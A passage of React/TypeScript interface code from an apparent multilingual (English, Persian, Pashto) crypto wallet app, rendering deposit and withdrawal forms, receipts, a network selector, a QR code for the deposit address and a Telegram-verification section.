                      <span>{lang === 'ps' ? 'د آنلاین ویب‌ټرمینل پرانیستل' : lang === 'fa' ? 'ورود به وب‌ترمینال آنلاین (WebTrader)' : 'Launch WebTrader Terminal'}</span>
                    </button>

                    <a
                      href="https://www.metatrader5.com/en/download"
                      target="_blank"
                      rel="noopener noreferrer"
                      className={`py-3 px-4 rounded-xl border font-medium text-xs flex items-center justify-center gap-2 transition-all ${
                        theme === 'light'
                          ? 'bg-slate-100 hover:bg-slate-200 text-slate-800 border-slate-200'
                          : 'bg-white/10 hover:bg-white/15 text-white border-white/10'
                      }`}
                    >
                      <Download className="w-4 h-4 text-[#0071e3] dark:text-[#2997ff]" />
                      <span>{lang === 'ps' ? 'د MT5 اپلیکیشن ډاونلوډ' : lang === 'fa' ? 'دانلود نرم‌افزار MetaTrader 5' : 'Download MT5 for PC & Mobile'}</span>
                    </a>
                  </div>
                </div>

                {/* Back to Wallet Button */}
                <button
                  type="button"
                  onClick={() => setActiveDrawer(null)}
                  className={`w-full py-3 rounded-xl transition-all text-xs sm:text-sm border cursor-pointer font-medium ${
                    theme === 'light'
                      ? 'bg-slate-100 hover:bg-slate-200 text-slate-800 border-slate-200'
                      : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                  }`}
                >
                  {lang === 'ps' ? 'بېرته والټ ته ستنېدل' : lang === 'fa' ? 'بستن و بازگشت به کیف پول' : 'Close & Return to Wallet'}
                </button>
              </div>
            ) : activeDrawer === 'deposit' ? (
              <div className="space-y-4 animate-fade-in" id="inline-deposit-form">
                {depositReceipt ? (
                  <div className={`border rounded-2xl p-6 space-y-6 text-sm animate-fade-in text-center transition-colors ${
                    theme === 'light' ? 'bg-white border-slate-200 shadow-xs text-[#1d1d1f]' : 'bg-[#161617] border-[#222224] text-white'
                  }`}>
                    <div className="w-16 h-16 rounded-full bg-emerald-500/10 border border-emerald-500/30 text-emerald-500 flex items-center justify-center mx-auto shadow-sm">
                      <CheckCircle className="w-9 h-9" />
                    </div>

                    <div className="space-y-1">
                      <h4 className={`font-bold text-lg tracking-tight ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                        {lang === 'ps' ? 'په بلاکچین کې بریالۍ زیرمه تایید شوه' : lang === 'fa' ? 'واریز موفق در شبکه بلاکچین' : 'Blockchain Deposit Confirmed'}
                      </h4>
                      <p className={`text-xs ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>
                        {lang === 'ps' 
                          ? 'زیرمه په بلاکچین کې تایید شوه او ستاسو ژوندي بیلانس ته اضافه شوه.' 
                          : lang === 'fa' 
                          ? 'مبلغ واریزی با موفقیت در بلاک استخراج شد و به موجودی زنده شما افزوده شد.' 
                          : 'Deposit has been confirmed on-chain and credited to your live balance.'}
                      </p>
                    </div>

                    <div className={`border rounded-xl p-4 text-left font-mono space-y-3 ${
                      theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#2d2d30]'
                    }`}>
                      <div className="flex justify-between items-center text-xs">
                        <span className="text-slate-500 font-normal">{lang === 'ps' ? 'جمع شوی مقدار' : lang === 'fa' ? 'مبلغ واریزشده' : 'Amount Credited'}</span>
                        <span className="text-emerald-500 font-bold text-base">+${depositReceipt.amount.toLocaleString('en-US', { minimumFractionDigits: 2 })} {depositReceipt.asset}</span>
                      </div>

                      <div className="flex justify-between items-center text-xs">
                        <span className="text-slate-500 font-normal">{lang === 'ps' ? 'بلاکچین شبکه' : lang === 'fa' ? 'شبکه بلاکچین' : 'Blockchain Network'}</span>
                        <span className={`font-semibold ${theme === 'light' ? 'text-slate-800' : 'text-slate-200'}`}>{depositReceipt.network}</span>
                      </div>

                      <div className="flex justify-between items-center text-xs">
                        <span className="text-slate-500 font-normal">{lang === 'ps' ? 'حالت' : lang === 'fa' ? 'وضعیت' : 'Status'}</span>
                        <span className="px-2 py-0.5 rounded border border-emerald-500/30 bg-emerald-500/10 text-emerald-500 text-[11px] font-semibold">
                          Confirmed on Blockchain
                        </span>
                      </div>

                      <div className="flex justify-between items-center text-xs">
                        <span className="text-slate-500 font-normal">{lang === 'en' ? 'Block Number' : lang === 'ps' ? 'د بلاک شمیره' : 'شماره بلاک'}</span>
                        <span className="text-[#0071e3] font-semibold">#{depositReceipt.blockNumber}</span>
                      </div>

                      <div className={`flex justify-between items-start text-xs pt-1 border-t ${theme === 'light' ? 'border-slate-200' : 'border-[#2d2d30]'}`}>
                        <span className="text-slate-500 font-normal shrink-0">{lang === 'ps' ? 'د زیرمې ادرس' : lang === 'fa' ? 'آدرس واریز' : 'Deposit Address'}</span>
                        <span className={`text-[11px] break-all max-w-[200px] text-right ${theme === 'light' ? 'text-slate-700' : 'text-slate-300'}`}>{depositReceipt.toAddress}</span>
                      </div>

                      <div className={`flex justify-between items-start text-xs pt-1 border-t ${theme === 'light' ? 'border-slate-200' : 'border-[#2d2d30]'}`}>
                        <span className="text-slate-500 font-normal shrink-0">{lang === 'en' ? 'TXID Hash' : lang === 'ps' ? 'د هش کوډ (TXID)' : 'کد رهگیری (TXID)'}</span>
                        <span className="text-[#0071e3] text-[10px] break-all max-w-[200px] text-right select-all">{depositReceipt.txHash}</span>
                      </div>
                    </div>

                    <button
                      type="button"
                      onClick={() => {
                        setDepositReceipt(null);
                        setActiveDrawer(null);
                      }}
                      className="w-full py-3 rounded-xl bg-[#0071e3] hover:bg-[#0077ed] text-white font-semibold text-sm transition-all shadow-md cursor-pointer"
                    >
                      {lang === 'ps' ? 'بشپړ شو او حسابونو ته ستنیدل' : lang === 'fa' ? 'بستن و بازگشت به حساب‌ها' : 'Done & Return to Accounts'}
                    </button>
                  </div>
                ) : (
                  <>
                    <div className={`flex items-center justify-between border-b pb-3 mb-2 ${theme === 'light' ? 'border-[#e5e5ea]' : 'border-[#222224]'}`}>
                      <button 
                        onClick={() => setActiveDrawer(null)} 
                        className={`p-2 rounded-xl transition-all cursor-pointer flex items-center justify-center border ${
                          theme === 'light' 
                            ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200' 
                            : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                        }`}
                        title={lang === 'ps' ? 'شا ته' : lang === 'fa' ? 'بازگشت' : 'Back'}
                      >
                        <ArrowLeft className="w-4 h-4" />
                      </button>
                      <h3 className={`font-semibold text-sm ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                        {lang === 'ps' ? 'زیرمه کول' : lang === 'fa' ? 'واریز' : 'Deposit'}
                      </h3>
                      <button 
                        onClick={() => {
                          setLastHistoryDrawer('deposit-history');
                          setActiveDrawer('deposit-history');
                        }} 
                        className={`text-slate-400 hover:text-white transition-colors cursor-pointer p-1.5 rounded-xl border ${
                          theme === 'light' 
                            ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200' 
                            : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                        }`}
                        title={lang === 'ps' ? 'د زیرمې تاریخچه' : lang === 'fa' ? 'تاریخچه واریز' : 'Deposit History'}
                      >
                        <Clock className="w-4 h-4" />
                      </button>
                    </div>

                    <div className="space-y-4 text-sm animate-fade-in">
                      {/* 1. Cryptocurrency Selection */}
                      <div className="space-y-2">
                        <div className="flex items-center justify-between">
                          <label className={`font-medium text-xs flex items-center gap-1.5 uppercase tracking-wider ${
                            theme === 'light' ? 'text-slate-700' : 'text-slate-300'
                          }`}>
                            <Coins className="w-3.5 h-3.5 text-[#0071e3]" />
                            {lang === 'ps' ? 'کوین' : lang === 'fa' ? 'کوین' : 'Coin'}
                          </label>
                        </div>

                        {/* Search Bar with default/selected token badge inside */}
                        <div className={`relative flex items-center text-sm px-3 py-2 rounded-2xl border transition-all ${
                          theme === 'light' 
                            ? 'bg-white text-[#1d1d1f] border-slate-200 focus-within:border-[#0071e3]' 
                            : 'bg-[#1e1e20] text-white border-[#2d2d30] focus-within:border-[#0071e3]'
                        }`}>
                          <Search className="w-4 h-4 text-slate-400 shrink-0 mr-2" />
                          
                          {/* Selected Token badge inside search box */}
                          <div className={`flex items-center gap-1.5 border px-2.5 py-1 rounded-xl text-xs font-medium shrink-0 mr-2 ${
                            theme === 'light' ? 'bg-slate-100 border-slate-200 text-[#1d1d1f]' : 'bg-[#2a2a2d] border-white/10 text-white'
                          }`}>
                            <span 
                              className="w-2.5 h-2.5 rounded-full" 
                              style={{ backgroundColor: resolveDepositAsset(depositAsset).color }}
                            />
                            <span>{depositAsset}</span>
                          </div>

                          <input 
                            type="text"
                            value={depositSearchQuery}
                            onChange={(e) => {
                              const val = e.target.value;
                              setDepositSearchQuery(val);
                              const cleanUpper = val.trim().toUpperCase();
                              const exactMatch = ALL_DEPOSIT_ASSETS.find(a => a.symbol === cleanUpper);
                              if (exactMatch) {
                                setDepositAsset(exactMatch.symbol);
                              }
                            }}
                            onKeyDown={(e) => {
                              if (e.key === 'Enter') {
                                e.preventDefault();
                                const cleanUpper = depositSearchQuery.trim().toUpperCase();
                                if (cleanUpper) {
                                  setDepositAsset(cleanUpper);
                                  setDepositSearchQuery("");
                                }
                              }
                            }}
                            placeholder={lang === 'ps' ? "لټون" : lang === 'fa' ? "جستجو" : "Search"}
                            className={`w-full bg-transparent text-sm focus:outline-none font-sans ${
                              theme === 'light' ? 'text-[#1d1d1f] placeholder:text-slate-400' : 'text-white placeholder:text-slate-500'
                            }`}
                          />
                          {depositSearchQuery && (
                            <button 
                              type="button"
                              onClick={() => setDepositSearchQuery("")}
                              className="text-slate-400 hover:text-white p-1 cursor-pointer shrink-0"
                            >
                              <X className="w-3.5 h-3.5" />
                            </button>
                          )}
                        </div>

                        {/* Search Autocomplete Suggestions */}
                        {depositSearchQuery.trim() && (() => {
                          const q = depositSearchQuery.toLowerCase().trim();
                          const matched = ALL_DEPOSIT_ASSETS.filter(item => 
                            item.symbol.toLowerCase().includes(q) || 
                            item.name.toLowerCase().includes(q) || 
                            item.nameFa.includes(q)
                          ).slice(0, 8);

                          const cleanUpper = depositSearchQuery.trim().toUpperCase();
                          const hasExact = matched.some(m => m.symbol === cleanUpper);

                          return (
                            <div className={`border rounded-2xl p-1.5 space-y-1 max-h-60 overflow-y-auto animate-fade-in z-20 ${
                              theme === 'light' ? 'bg-white border-slate-200 shadow-xl' : 'bg-[#1c1c1e] border-white/10 shadow-2xl'
                            }`}>
                              {matched.map(item => (
                                <button
                                  key={item.symbol}
                                  type="button"
                                  onClick={() => {
                                    setDepositAsset(item.symbol);
                                    setDepositSearchQuery("");
                                  }}
                                  className={`w-full p-2 rounded-xl flex items-center justify-between text-left transition-all cursor-pointer group ${
                                    theme === 'light' ? 'hover:bg-slate-100' : 'hover:bg-white/10'
                                  }`}
                                >
                                  <div className="flex items-center gap-2.5">
                                    <div 
                                      className="w-7 h-7 rounded-lg flex items-center justify-center font-bold text-xs text-white shadow-sm"
                                      style={{ backgroundColor: item.color }}
                                    >
                                      {item.symbol.slice(0, 3)}
                                    </div>
                                    <div>
                                      <div className={`font-semibold text-xs group-hover:text-[#0071e3] ${
                                        theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                                      }`}>
                                        {item.symbol}
                                      </div>
                                      <div className={`text-[10px] ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                                        {lang === 'ps' ? (item as any).namePs || item.name : lang === 'fa' ? item.nameFa : item.name}
                                      </div>
                                    </div>
                                  </div>
                                  <span className="text-xs text-[#0071e3] font-medium opacity-0 group-hover:opacity-100 transition-opacity">
                                    {lang === 'ps' ? 'ټاکل' : lang === 'fa' ? 'انتخاب' : 'Select'}
                                  </span>
                                </button>
                              ))}

                              {/* If custom coin not in quick catalog, allow instant dynamic selection */}
                              {!hasExact && cleanUpper.length >= 2 && (
                                <button
                                  type="button"
                                  onClick={() => {
                                    setDepositAsset(cleanUpper);
                                    setDepositSearchQuery("");
                                  }}
                                  className={`w-full p-2.5 rounded-xl border flex items-center justify-between text-left transition-all cursor-pointer ${
                                    theme === 'light'
                                      ? 'bg-blue-50/70 border-blue-200 hover:bg-blue-100'
                                      : 'bg-[#0071e3]/10 border-[#0071e3]/30 hover:bg-[#0071e3]/20'
                                  }`}
                                >
                                  <div className="flex items-center gap-2">
                                    <div className="w-7 h-7 rounded-lg bg-[#0071e3] text-white flex items-center justify-center font-bold text-xs">
                                      {cleanUpper.slice(0, 3)}
                                    </div>
                                    <div>
                                      <div className={`font-semibold text-xs ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                                        {lang === 'ps' ? `د ${cleanUpper} ټاکل` : lang === 'fa' ? `انتخاب ${cleanUpper}` : `Select ${cleanUpper}`}
                                      </div>
                                      <div className={`text-[10px] ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                                        {lang === 'ps' ? 'د ټولو شبکو ملاتړ' : lang === 'fa' ? 'پشتیبانی از تمامی شبکه‌های انتقال' : 'Multi-chain deposit support'}
                                      </div>
                                    </div>
                                  </div>
                                  <Check className="w-4 h-4 text-[#0071e3]" />
                                </button>
                              )}
                            </div>
                          );
                        })()}
                      </div>

                      {/* 2. Blockchain Network Selector */}
                      {(() => {
                        const selectedCoinObj = resolveDepositAsset(depositAsset);
                        
                        return (
                          <div className={`space-y-2 pt-2 border-t ${theme === 'light' ? 'border-slate-200' : 'border-[#222224]'}`}>
                            <div className="flex items-center justify-between">
                              <label className={`font-medium text-xs flex items-center gap-1.5 uppercase tracking-wider ${
                                theme === 'light' ? 'text-slate-700' : 'text-slate-300'
                              }`}>
                                <Layers className="w-3.5 h-3.5 text-slate-400" />
                                {lang === 'ps' ? 'شبکه' : lang === 'fa' ? 'شبکه' : 'Chain'}
                              </label>
                            </div>

                            {/* Network Selector */}
                            <div className={`flex items-center px-3.5 py-2.5 rounded-2xl border transition-all ${
                              theme === 'light' 
                                ? 'bg-slate-100 border-slate-200' 
                                : 'bg-black/40 border-white/10 hover:border-white/20 backdrop-blur-md shadow-inner'
                            }`}>
                              <select
                                value={depositNetwork}
                                onChange={(e) => setDepositNetwork(e.target.value)}
                                className={`bg-transparent text-xs sm:text-sm font-normal focus:outline-none cursor-pointer tracking-tight flex-1 w-full ${
                                  theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                                }`}
                              >
                                {selectedCoinObj.networks.map(net => {
                                  const getOnChainExactTime = (netId: string) => {
                                    switch (netId) {
                                      case 'TRC20':
                                      case 'TRX':
                                        return '19 Conf (~57s)';
                                      case 'BEP20':
                                      case 'BSC':
                                      case 'OPBNB':
                                        return '15 Conf (~45s)';
                                      case 'ERC20':
                                      case 'ETH':
                                        return '12 Conf (~2.4m)';
                                      case 'SOL':
                                        return '31 Conf (~12s)';
                                      case 'BTC':
                                        return '2 Conf (~20m)';
                                      case 'ARBITRUM':
                                        return '20 Conf (~5s)';
                                      case 'BASE':
                                      case 'OPTIMISM':
                                      case 'OP':
                                        return '15 Conf (~30s)';
                                      case 'POLYGON':
                                        return '128 Conf (~4.2m)';
                                      case 'AVAX':
                                        return '1 Conf (~2s)';
                                      case 'TON':
                                        return '6 Conf (~30s)';
                                      case 'DOGE':
                                        return '6 Conf (~6m)';
                                      case 'LTC':
                                        return '6 Conf (~15m)';
                                      case 'XRP':
                                        return '1 Conf (~4s)';
                                      case 'ADA':
                                        return '15 Conf (~5m)';
                                      case 'SUI':
                                      case 'APT':
                                        return '1 Conf (~1s)';
                                      case 'NEAR':
                                        return '2 Conf (~2s)';
                                      default:
                                        return '15 Conf (~45s)';
                                    }
                                  };
                                  return (
                                    <option key={net.id} value={net.id} className={theme === 'light' ? 'bg-white text-slate-800' : 'bg-[#1c1c1f] text-white'}>
                                      {net.name} • {getOnChainExactTime(net.id)}
                                    </option>
                                  );
                                })}
                              </select>
                            </div>
                          </div>
                        );
                      })()}

                      {/* QR Code and Wallet Address */}
                      {(() => {
                        const currentAddress = getDepositAddress(depositAsset, depositNetwork);
                        return (
                          <div className="space-y-3 font-mono text-center">
                            <div className="flex items-center justify-between text-xs text-slate-500 font-sans">
                              <span>{lang === 'ps' ? 'د بټوې پته' : lang === 'fa' ? 'آدرس کیف پول' : 'Wallet Address'}</span>
                              <span className="text-[10px] text-emerald-500 font-medium flex items-center gap-1 bg-emerald-500/10 px-2 py-0.5 rounded-full border border-emerald-500/20">
                                <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 animate-pulse"></span>
                                {lang === 'ps' ? 'د بلاکچین رسمي پته' : lang === 'fa' ? 'آدرس ۱۰۰٪ واقعی بلاکچین' : '100% Real Blockchain Address'}
                              </span>
                            </div>
                            
                            {/* QR Code */}
                            {currentAddress && (
                              <div className="flex flex-col items-center justify-center p-3 bg-white rounded-xl w-52 h-52 mx-auto shadow-md border border-slate-200 animate-fade-in">
                                <img
                                  src={`https://api.qrserver.com/v1/create-qr-code/?size=250x250&data=${encodeURIComponent(currentAddress)}`}
                                  alt="Deposit QR Code"
                                  className="w-48 h-48"
                                  referrerPolicy="no-referrer"
                                />
                              </div>
                            )}

                            <div className={`select-all break-all text-xs font-normal py-2 flex items-center justify-center gap-2 ${
                              theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'
                            }`}>
                              <span className="text-center font-mono break-all leading-relaxed select-all flex-1">{currentAddress || "Loading..."}</span>
                            </div>

                            <div className="flex gap-2">
                              <button 
                                type="button"
                                onClick={() => {
                                  if (currentAddress) {
                                    navigator.clipboard.writeText(currentAddress);
                                    triggerToast(lang === 'ps' ? "د بټوې ادرس کاپي شو" : lang === 'fa' ? "آدرس کیف‌پول کپی شد" : "Address copied to clipboard");
                                  }
                                }}
                                className={`flex-1 py-2 rounded-xl font-medium transition-all text-xs flex items-center justify-center gap-1.5 cursor-pointer border ${
                                  theme === 'light'
                                    ? 'bg-slate-100 hover:bg-slate-200 text-slate-800 border-slate-200'
                                    : 'bg-[#222224] hover:bg-[#2d2d30] text-white border-[#2d2d30]'
                                }`}
                              >
                                <Copy className="w-3.5 h-3.5 text-[#0071e3]" />
                                {lang === 'ps' ? 'کاپي' : lang === 'fa' ? 'کپی' : 'Copy'}
                              </button>
                              <button 
                                type="button"
                                onClick={() => {
                                  if (currentAddress) {
                                    if (navigator.share) {
                                      navigator.share({
                                        title: `Deposit (${depositNetwork})`,
                                        text: currentAddress,
                                      }).catch(() => {});
                                    } else {
                                      navigator.clipboard.writeText(currentAddress);
                                      triggerToast(lang === 'ps' ? "ادرس کاپي شو" : lang === 'fa' ? "آدرس کپی شد" : "Address copied");
                                    }
                                  }
                                }}
                                className={`flex-1 py-2 rounded-xl font-medium transition-all text-xs flex items-center justify-center gap-1.5 cursor-pointer border ${
                                  theme === 'light'
                                    ? 'bg-slate-100 hover:bg-slate-200 text-slate-800 border-slate-200'
                                    : 'bg-[#222224] hover:bg-[#2d2d30] text-white border-[#2d2d30]'
                                }`}
                              >
                                <Share2 className="w-3.5 h-3.5 text-[#0071e3]" />
                                {lang === 'ps' ? 'شریکول' : lang === 'fa' ? 'اشتراک‌گذاری' : 'Share'}
                              </button>
                            </div>
                          </div>
                        );
                      })()}
                    </div>
                  </>
                )}
              </div>
            ) : activeDrawer === 'withdraw' ? (
              <div className="space-y-4 animate-fade-in" id="inline-withdraw-form">
                {withdrawReceipt ? (() => {
                  const liveReceiptTx = (wallet.transactions || []).find(
                    (t: any) => t.id === withdrawReceipt.txId || t.timestamp === withdrawReceipt.timestamp
                  );
                  const currentReceiptStatus = liveReceiptTx?.status || withdrawReceipt.status;
                  const currentReceiptTxId = liveReceiptTx?.txHash || liveReceiptTx?.txId || liveReceiptTx?.id || withdrawReceipt.txId;
                  const currentReceiptFrom = liveReceiptTx?.fromAddress || withdrawReceipt.fromAddress;
                  const currentReceiptTo = liveReceiptTx?.toAddress || withdrawReceipt.address;
                  const currentReceiptAmount = liveReceiptTx?.amount || withdrawReceipt.amount;
                  const currentReceiptAsset = liveReceiptTx?.coin || withdrawReceipt.asset;
                  const currentReceiptNetwork = liveReceiptTx?.network || withdrawReceipt.network;
                  const currentReceiptGasFee = liveReceiptTx?.gasFee || withdrawReceipt.fee;

                  const isPending = String(currentReceiptStatus).toLowerCase().includes('pending') || String(currentReceiptStatus).toLowerCase().includes('process');
                  const isFailed = String(currentReceiptStatus).toLowerCase().includes('fail') || String(currentReceiptStatus).toLowerCase().includes('reject');

                  return (
                    <div className="space-y-4" id="withdraw-receipt-container">
                      <div className={`flex items-center justify-between border-b pb-3 mb-2 ${theme === 'light' ? 'border-[#e5e5ea]' : 'border-[#222224]'}`}>
                        <button 
                          onClick={() => {
                            setWithdrawReceipt(null);
                            setWithdrawStep('select-coin');
                            setActiveDrawer(null);
                          }} 
                          className={`p-2 rounded-xl transition-all border cursor-pointer flex items-center justify-center ${
                            theme === 'light'
                              ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200'
                              : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                          }`}
                          title={lang === 'fa' ? 'بستن' : 'Close'}
                        >
                          <ArrowLeft className="w-4 h-4" />
                        </button>
                        <h3 className={`font-semibold text-sm flex items-center gap-1.5 ${isPending ? 'text-[#0071e3]' : isFailed ? 'text-red-500' : 'text-green-500'}`}>
                          {isPending ? <Clock className="w-4 h-4 animate-pulse" /> : isFailed ? <X className="w-4 h-4" /> : <Check className="w-4 h-4" />}
                          {lang === 'ps' ? 'د ایستلو رسید' : lang === 'fa' ? 'رسید برداشت' : 'Withdrawal Receipt'}
                        </h3>
                        <div className="w-8"></div>
                      </div>

                      <div className={`border rounded-2xl p-5 space-y-4 text-sm animate-fade-in ${
                        theme === 'light' ? 'bg-white border-slate-200 shadow-xs' : 'bg-[#161617] border-[#222224]'
                      }`}>
                        <div className="text-center py-2 space-y-1">
                          <div className={`w-12 h-12 rounded-full flex items-center justify-center mx-auto border ${
                            isPending 
                              ? 'bg-[#0071e3]/10 text-[#0071e3] border-[#0071e3]/20 animate-pulse' 
                              : isFailed 
                                ? 'bg-red-500/10 text-red-500 border-red-500/20' 
                                : 'bg-green-500/10 text-green-500 border-green-500/20'
                          }`}>
                            {isPending ? <Clock className="w-6 h-6" /> : isFailed ? <X className="w-6 h-6" /> : <Check className="w-6 h-6" />}
                          </div>
                          <h4 className={`text-xs uppercase tracking-widest font-normal ${isPending ? 'text-[#0071e3]' : isFailed ? 'text-red-500' : 'text-green-500'}`}>
                            {currentReceiptStatus}
                          </h4>
                          <div className={`text-2xl font-mono mt-1 ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                            {currentReceiptAmount.toLocaleString()} <span className="text-sm text-slate-400">{currentReceiptAsset}</span>
                          </div>
                        </div>

                        <div className={`border-t pt-4 space-y-3 ${theme === 'light' ? 'border-slate-200' : 'border-[#222224]'}`}>
                          <div className="flex justify-between items-center text-xs">
                            <span className="text-slate-500 font-normal">{lang === 'ps' ? 'مقدار' : lang === 'fa' ? 'مبلغ' : 'Amount'}</span>
                            <span className={`font-mono font-normal ${theme === 'light' ? 'text-slate-800' : 'text-slate-200'}`}>{currentReceiptAmount} {currentReceiptAsset}</span>
                          </div>

                          <div className="flex justify-between items-start text-xs">
                            <span className="text-slate-500 font-normal shrink-0">{lang === 'ps' ? 'له حسابه' : lang === 'fa' ? 'از حساب' : 'From Account'}</span>
                            <span className={`font-mono text-right break-all max-w-[190px] leading-relaxed ${theme === 'light' ? 'text-slate-800' : 'text-slate-200'}`}>{currentReceiptFrom}</span>
                          </div>

                          <div className="flex justify-between items-start text-xs">
                            <span className="text-slate-500 font-normal shrink-0">{lang === 'ps' ? 'مقصد ادرس' : lang === 'fa' ? 'به آدرس مقصد' : 'To Address'}</span>
                            <span className={`font-mono text-right break-all max-w-[190px] leading-relaxed ${theme === 'light' ? 'text-slate-800' : 'text-slate-200'}`}>{currentReceiptTo}</span>
                          </div>

                          <div className="flex justify-between items-center text-xs">
                            <span className="text-slate-500 font-normal">{lang === 'ps' ? 'نېټه او وخت' : lang === 'fa' ? 'تاریخ و زمان' : 'Date & Time'}</span>
                            <span className={`font-normal ${theme === 'light' ? 'text-slate-800' : 'text-slate-200'}`}>{new Date(withdrawReceipt.timestamp).toLocaleString()}</span>
                          </div>

                          <div className="flex justify-between items-center text-xs">
                            <span className="text-slate-500 font-normal">{lang === 'ps' ? 'شبکه' : lang === 'fa' ? 'شبکه' : 'Network'}</span>
                            <span className={`font-normal ${theme === 'light' ? 'text-slate-800' : 'text-slate-200'}`}>{currentReceiptNetwork}</span>
                          </div>

                          <div className="flex justify-between items-center text-xs">
                            <span className="text-slate-500 font-normal">{lang === 'ps' ? 'د شبکې فیس' : lang === 'fa' ? 'کارمزد شبکه' : 'Gas Fee'}</span>
                            <span className={`font-mono font-normal ${theme === 'light' ? 'text-slate-800' : 'text-slate-200'}`}>{currentReceiptGasFee}</span>
                          </div>

                          <div className="flex justify-between items-center text-xs">
                            <span className="text-slate-500 font-normal">{lang === 'ps' ? 'حالت' : lang === 'fa' ? 'وضعیت' : 'Status'}</span>
                            <span className={`px-2 py-0.5 rounded border font-mono font-normal ${
                              isPending 
                                ? 'text-[#0071e3] bg-[#0071e3]/10 border-[#0071e3]/20' 
                                : isFailed 
                                  ? 'text-red-500 bg-red-500/10 border-red-500/20' 
                                  : 'text-green-500 bg-green-500/10 border-green-500/20'
                            }`}>
                              {currentReceiptStatus}
                            </span>
                          </div>

                          <div className="flex justify-between items-start text-xs">
                            <span className="text-slate-500 font-normal shrink-0">TXID</span>
                            <span className="text-slate-400 font-mono text-[10px] break-all text-right max-w-[190px] select-all">{currentReceiptTxId}</span>
                          </div>

                          {(withdrawReceipt.explorerUrl || (currentReceiptTxId && currentReceiptTxId.length > 20)) && (
                            <div className="pt-2">
                              <a
                                href={withdrawReceipt.explorerUrl || getBlockchainExplorerUrl(currentReceiptNetwork, currentReceiptTxId)}
                                target="_blank"
                                rel="noopener noreferrer"
                                className="w-full py-2 px-3 rounded-xl bg-[#0071e3]/15 hover:bg-[#0071e3]/25 text-[#0071e3] border border-[#0071e3]/30 flex items-center justify-center gap-1.5 text-xs font-medium transition-all"
                              >
                                <ExternalLink className="w-3.5 h-3.5" />
                                <span>{lang === 'ps' ? 'په بلاکچین اکسپلورر کې کتل' : lang === 'fa' ? 'مشاهده در کاوشگر بلاکچین' : 'View on Blockchain Explorer'}</span>
                              </a>
                            </div>
                          )}
                        </div>

                        <button
                          type="button"
                          onClick={() => {
                            setWithdrawReceipt(null);
                            setWithdrawStep('select-coin');
                            setActiveDrawer(null);
                          }}
                          className="w-full py-2.5 rounded-xl bg-[#0071e3] hover:bg-[#0077ed] text-white font-semibold text-sm transition-all cursor-pointer shadow-xs"
                        >
                          {lang === 'ps' ? 'بشپړ شو' : lang === 'fa' ? 'تایید و بستن' : 'Done'}
                        </button>
                      </div>
                    </div>
                  );
                })() : withdrawStep === 'select-coin' ? (
                  <div className="space-y-4 animate-fade-in" id="withdraw-step-select-coin">
                      <div className={`flex items-center justify-between border-b pb-3 mb-2 ${theme === 'light' ? 'border-[#e5e5ea]' : 'border-[#222224]'}`}>
                        <button 
                          onClick={() => setActiveDrawer(null)} 
                          className={`p-2 rounded-xl transition-all cursor-pointer flex items-center justify-center border ${
                            theme === 'light' 
                              ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200' 
                              : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                          }`}
                          title={lang === 'ps' ? 'شا ته' : lang === 'fa' ? 'بازگشت' : 'Back'}
                        >
                          <ArrowLeft className="w-4 h-4" />
                        </button>
                        <h3 className={`font-semibold text-sm ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                          {lang === 'ps' ? 'سکې' : lang === 'fa' ? 'کوین‌ها' : 'Coins'}
                        </h3>
                        <button 
                          onClick={() => {
                            setLastHistoryDrawer('withdraw-history');
                            setActiveDrawer('withdraw-history');
                          }} 
                          className={`text-slate-400 hover:text-white transition-colors cursor-pointer p-1.5 rounded-xl border ${
                            theme === 'light' 
                              ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200' 
                              : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                          }`}
                          title={lang === 'ps' ? 'د ایستلو تاریخچه' : lang === 'fa' ? 'تاریخچه برداشت' : 'Withdrawal History'}
                        >
                          <Clock className="w-4 h-4" />
                        </button>
                      </div>

                      {/* Separate Account Sections for Withdrawal (Only shown if show_* === 1, hidden if 0) */}
                      {liveShowTelegram === 1 && (
                        <div id="withdraw-section-telegram" className={`border rounded-xl p-3 sm:p-3.5 space-y-2.5 transition-all animate-fade-in ${
                          theme === 'light' ? 'bg-white border-slate-200 shadow-xs' : 'bg-[#161617] border-[#222224]'
                        }`}>
                          <div className="flex items-center justify-between">
                            <div className="flex items-center gap-2.5">
                              <div className="w-8 h-8 rounded-xl bg-[#229ED9]/15 flex items-center justify-center text-[#229ED9] shrink-0">
                                <MessageSquare className="w-4 h-4 text-[#229ED9]" />
                              </div>
                              <div>
                                <span className={`text-xs font-semibold block ${theme === 'light' ? 'text-slate-800' : 'text-slate-100'}`}>
                                  Telegram
                                </span>
                                <span className="text-[11px] text-slate-400">
                                  {lang === 'ps' ? 'د ټیلیګرام حساب نښلول' : lang === 'fa' ? 'اتصال حساب تلگرام جهت تایید برداشت' : 'Telegram verification for withdrawal'}
                                </span>
                              </div>
                            </div>
                            {isTelegramConnected ? (
                              <span className="text-[11px] text-emerald-500 font-semibold flex items-center gap-1 bg-emerald-500/10 px-2.5 py-1 rounded-lg border border-emerald-500/20">
                                <Check className="w-3.5 h-3.5 text-emerald-500" />
                                <span>{lang === 'ps' ? 'وصل شو' : lang === 'fa' ? 'متصل شد' : 'Connected'}</span>
                              </span>
                            ) : (
